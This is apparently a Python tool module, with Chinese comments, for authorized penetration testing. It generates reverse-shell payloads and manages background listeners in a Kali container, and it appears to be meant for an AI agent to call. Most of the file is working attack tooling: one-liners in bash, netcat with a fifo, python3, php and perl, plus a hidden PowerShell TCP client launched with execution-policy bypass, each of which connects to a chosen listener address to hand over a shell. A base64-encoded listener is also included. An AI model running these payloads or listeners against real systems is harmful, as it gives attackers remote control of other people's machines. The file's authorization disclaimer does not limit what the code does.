"""反弹 Shell payload 生成与 Kali 后台监听管理（授权黑盒测试 / 漏洞复现）。

- payload 全部为本地字符串生成，不执行；
- listen/status/stop 通过 tools._exec_shell 在 Kali 容器内管理后台监听，
  自动选择 ncat / nc / socat，都没有时用内置 python3 TCP 监听兜底；
  日志与 pid 落在共享卷 /data/listeners；
- 交互式 shell 建议在 Web 终端直接运行 rlwrap ncat -lvnp <port>，
  后台监听主要用于记录回连与日志。
"""
from __future__ import annotations

import base64
import re
import urllib.parse

LISTENER_DIR = "/data/listeners"
DEFAULT_PORT = 4444

# 无 ncat/nc/socat 时的兜底监听：接受连接并把对端数据写入日志（stdin 在后台为 /dev/null）。
_LISTENER_PY = r'''
import socket, sys, threading, datetime
port = int(sys.argv[1])
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", port))
s.listen(8)
print(f"[py-listener] LISTENING 0.0.0.0:{port}", flush=True)

def relay(src, dst):
    try:
        while True:
            d = src.recv(4096)
            if not d:
                break
            dst.sendall(d)
    except Exception:
        pass

while True:
    c, a = s.accept()
    ts = datetime.datetime.now().isoformat(timespec="seconds")
    print(f"[py-listener] CONNECT {a[0]}:{a[1]} at {ts}", flush=True)
    threading.Thread(target=relay, args=(c, sys.stdout.buffer), daemon=True).start()
    threading.Thread(target=relay, args=(sys.stdin.buffer, c), daemon=True).start()
'''
_LISTENER_PY_B64 = base64.b64encode(_LISTENER_PY.encode("utf-8")).decode("ascii")

# 各语言反弹 shell（LHOST/LPORT 运行时填充）。
def _payloads(lhost: str, lport: int) -> dict[str, str]:
    return {
        "bash": f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
        "bash_named_pipe": (
            f"0<&196;exec 196<>/dev/tcp/{lhost}/{lport}; "
            "sh <&196 >&196 2>&1"
        ),
        "nc_fifo": (
            "rm -f /tmp/.psx; mkfifo /tmp/.psx; "
            f"cat /tmp/.psx | /bin/sh -i 2>&1 | nc {lhost} {lport} > /tmp/.psx"
        ),
        "nc_e": f"nc -e /bin/bash {lhost} {lport}",
        "python3": (
            "python3 -c 'import socket,subprocess,os;"
            f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{lhost}\",{lport}));"
            "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            "subprocess.call([\"/bin/sh\",\"-i\"])'"
        ),
        "php": (
            f"php -r '$s=fsockopen(\"{lhost}\",{lport});"
            "exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ),
        "perl": (
            "perl -e 'use Socket;$i=\"" + lhost + "\";$p=" + str(lport) + ";"
            "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            "if(connect(S,sockaddr_in($p,inet_aton($i)))){"
            "open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");"
            "exec(\"/bin/sh -i\");};'"
        ),
        "powershell": (
            f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
            f"\"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
            "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
            "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
            "$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);"
            "$r=(iex $d 2>&1 | Out-String);"
            "$rb=([text.encoding]::ASCII).GetBytes($r);"
            "$s.Write($rb,0,$rb.Length);$s.Flush()}\""
        ),
    }


def normalize_port(port) -> int:
    try:
        p = int(port or DEFAULT_PORT)
    except (TypeError, ValueError):
        p = DEFAULT_PORT
    if not (1024 <= p <= 65535):
        raise ValueError("端口需在 1024-65535 之间")
    return p


def build_payload_text(lhost: str, lport: int, shell: str = "auto",
                       encode: bool = False) -> str:
    lhost = (lhost or "").strip()
    if not lhost:
        raise ValueError("缺少 LHOST（目标可达的监听地址，可用 action=detect_lhost 自动探测）")
    p = _payloads(lhost, lport)
    shell = (shell or "auto").strip().lower()
    if shell in ("", "auto", "all"):
        items = list(p.items())
    elif shell in p:
        items = [(shell, p[shell])]
    else:
        raise ValueError(f"不支持的 shell 类型：{shell}；可选 {', '.join(p)} 或 auto")

    lines = [
        f"反弹 Shell Payload（LHOST={lhost} LPORT={lport}）",
        "监听端（Kali，优先 ncat；没有则 nc/socat，或让 AI 调 reverse_shell action=listen 自动起）：",
        f"  ncat -lvnp {lport}",
        f"  nc -lvnp {lport}                # netcat-openbsd",
        f"  rlwrap -cAr ncat -lvnp {lport}  # 有 rlwrap 时交互更稳定（方向键/历史）",
        "  缺工具时：apt-get update && apt-get install -y ncat rlwrap netcat-openbsd",
        "",
    ]
    for name, cmd in items:
        lines.append(f"[{name}]")
        lines.append("  " + cmd)
        if encode:
            lines.append("  URL编码: " + urllib.parse.quote(cmd, safe=""))
        lines.append("")
    lines += [
        "说明：",
        "1) 先在 Kali 起监听，再让目标执行 payload；回连后用 id/whoami/hostname 验证权限。",
        "2) 外部/公网目标要求 LHOST 对目标可达：Kali 需有公网 IP、做端口映射，或经 VPS/frp 中转；",
        "   容器内监听默认不发布到宿主机，本机/同 Docker 网络目标可直接用 Kali 内网 IP。",
        "3) 拿到 shell 后建议立即执行：id; hostname; ip a; uname -a; 并记录会话与命令，供客户报告复现。",
        "4) 仅用于已授权目标的漏洞复现；不要做长期驻留、横向破坏或删改目标数据。",
    ]
    return "\n".join(lines)


def listener_start_cmd(port: int) -> str:
    # 运行时按 ncat -> nc -> socat -> python3 兜底选择；pid/log 仍按端口落盘。
    return (
        f"mkdir -p {LISTENER_DIR} && "
        f"if [ -f {LISTENER_DIR}/{port}.pid ] && kill -0 \"$(cat {LISTENER_DIR}/{port}.pid)\" 2>/dev/null; then "
        f"echo ALREADY_RUNNING port={port} pid=$(cat {LISTENER_DIR}/{port}.pid); "
        f"else "
        f"TOOL=none; LAUNCH=''; "
        f"if command -v ncat >/dev/null 2>&1; then TOOL=ncat; LAUNCH=\"ncat -lkvnp {port}\"; "
        f"elif command -v nc >/dev/null 2>&1; then TOOL=nc; LAUNCH=\"nc -lkvnp {port}\"; "
        f"elif command -v socat >/dev/null 2>&1; then TOOL=socat; LAUNCH=\"socat TCP-LISTEN:{port},reuseaddr,fork STDOUT\"; "
        f"elif command -v python3 >/dev/null 2>&1; then "
        f"echo '{_LISTENER_PY_B64}' | base64 -d > {LISTENER_DIR}/listener.py; "
        f"TOOL=python3; LAUNCH=\"python3 {LISTENER_DIR}/listener.py {port}\"; "
        f"else echo 'NO_LISTENER_TOOL: 请先 apt-get install -y ncat rlwrap netcat-openbsd'; exit 2; fi; "
        f"nohup $LAUNCH >{LISTENER_DIR}/{port}.log 2>&1 </dev/null & "
        f"echo $! > {LISTENER_DIR}/{port}.pid; sleep 1.5; "
        f"echo STARTED tool=$TOOL port={port} pid=$(cat {LISTENER_DIR}/{port}.pid); "
        f"ss -ltnp 2>/dev/null | grep ':{port} ' || echo '(ss 未显示，可稍后用 status 查看日志)'; "
        f"fi"
    )


def listener_status_cmd() -> str:
    return (
        f"echo '== pid 状态 =='; "
        f"for pf in {LISTENER_DIR}/*.pid; do [ -e \"$pf\" ] || continue; "
        f"p=$(basename \"$pf\" .pid); pid=$(cat \"$pf\" 2>/dev/null); "
        f"if kill -0 \"$pid\" 2>/dev/null; then echo \"LISTENING port=$p pid=$pid\"; "
        f"else echo \"DEAD port=$p pid=$pid\"; fi; done; "
        f"echo '== 监听进程 =='; "
        f"ps -ef | grep -E '[n]cat -[a-zA-Z]*vnp|[n]c -[a-zA-Z]*vnp|socat TCP-LISTEN|listener\\.py' || echo '(无监听进程)'; "
        f"echo '== 监听套接字 =='; ss -ltnp 2>/dev/null | grep -E 'LISTEN' | head -20 || true; "
        f"echo '== 最近回连日志 =='; "
        f"for lf in {LISTENER_DIR}/*.log; do [ -e \"$lf\" ] || continue; "
        f"echo \"--- $lf\"; tail -n 25 \"$lf\"; done"
    )


def listener_stop_cmd(port: int) -> str:
    return (
        f"if [ -f {LISTENER_DIR}/{port}.pid ]; then "
        f"pid=$(cat {LISTENER_DIR}/{port}.pid); "
        f"kill \"$pid\" 2>/dev/null && echo \"STOPPED port={port} pid=$pid\" || echo \"NO_PROCESS port={port} pid=$pid\"; "
        f"rm -f {LISTENER_DIR}/{port}.pid; "
        f"else echo \"NO_PID_FILE port={port}\"; fi"
    )


def parse_lhost(text: str) -> str:
    """从 detect_lhost_cmd 输出解析首个可用 IPv4；优先私网地址，跳过命令回显行与回环。"""
    if not text:
        return ""
    ips: list[str] = []
    for line in str(text).splitlines():
        if line.lstrip().startswith("$"):  # _exec_shell 会把命令本身回显在首行
            continue
        for ip in re.findall(r"(?<!\d)(?:\d{1,3}\.){3}\d{1,3}(?!\d)", line):
            parts = [int(x) for x in ip.split(".")]
            if all(0 <= p <= 255 for p in parts) and not ip.startswith("127."):
                ips.append(ip)
    for ip in ips:
        a, b = int(ip.split(".")[0]), int(ip.split(".")[1])
        if a == 10 or (a == 172 and 16 <= b <= 31) or (a == 192 and b == 168):
            return ip
    return ips[0] if ips else ""


def listener_status_one_cmd(port: int) -> str:
    """查询指定端口后台监听的进程状态与最近回连日志（供主机运维面板轮询）。"""
    return (
        f"pf={LISTENER_DIR}/{port}.pid; "
        f"if [ -f \"$pf\" ] && kill -0 \"$(cat \"$pf\")\" 2>/dev/null; then "
        f"echo RUNNING port={port} pid=$(cat \"$pf\"); "
        f"else echo STOPPED port={port}; fi; "
        f"echo '== LOG =='; tail -n 30 {LISTENER_DIR}/{port}.log 2>/dev/null || true"
    )


def detect_lhost_cmd() -> str:
    return (
        "echo '== hostname -I =='; hostname -I 2>/dev/null; "
        "echo '== 内网 IPv4 =='; "
        "ip -4 addr show 2>/dev/null | grep -oP '(?<=inet\\s)\\d+(\\.\\d+){3}' | grep -v '^127\\.' | head -5; "
        "echo '== 默认路由出口 =='; ip route get 1.1.1.1 2>/dev/null | awk '{print $7; exit}'"
    )
